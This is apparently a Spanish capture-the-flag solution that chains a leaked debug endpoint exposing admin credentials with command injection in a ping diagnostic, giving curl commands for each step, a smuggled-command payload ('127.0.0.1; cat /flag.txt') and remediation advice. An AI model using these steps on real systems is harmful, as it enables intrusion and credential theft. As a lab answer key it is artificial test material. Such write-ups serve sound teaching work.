# Solución: Cadena de RCE

## Vulnerabilidad

Tres fallos encadenados en una API NestJS:

1. **Reconocimiento:** `robots.txt` anuncia las rutas `/admin` y `/api/debug`.
2. **Exposición de credenciales (CWE-200):** `GET /api/debug/env` devuelve variables de entorno,
   entre ellas el usuario y la contraseña del administrador.
3. **Inyección de comandos (CWE-78):** `POST /admin/diagnostico`, protegido con Basic Auth, concatena
   el parámetro `host` en una orden `ping` que se ejecuta con `exec()`, es decir, con una shell.

## Herramientas

`curl` (o Burp Suite) y `base64`.

## Pasos

1. Reconocimiento:

   ```bash
   curl http://<IP>/robots.txt
   ```

2. Lee la configuración expuesta y apunta las credenciales de administrador:

   ```bash
   curl http://<IP>/api/debug/env
   ```

3. Comprueba que entras en el panel con Basic Auth (`curl -u` construye la cabecera):

   ```bash
   curl -u '<usuario>:<contraseña>' http://<IP>/admin
   ```

4. Inyecta una orden en el diagnóstico de red y lee la flag:

   ```bash
   curl -u '<usuario>:<contraseña>' -H 'Content-Type: application/json' \
        -d '{"host":"127.0.0.1; cat /flag.txt"}' http://<IP>/admin/diagnostico
   ```

   La salida del comando incluye la flag.

## La flag

Cambia en cada instancia: tiene la forma `CTF{..._<16 caracteres hexadecimales>}`.

## Cómo se corrige

Quitar el endpoint de depuración en producción, no guardar contraseñas en variables leídas por la
aplicación sin protección, ejecutar el ping sin shell (`execFile("ping", ["-c", "1", host])`) y validar
`host` como IP o nombre de dominio.
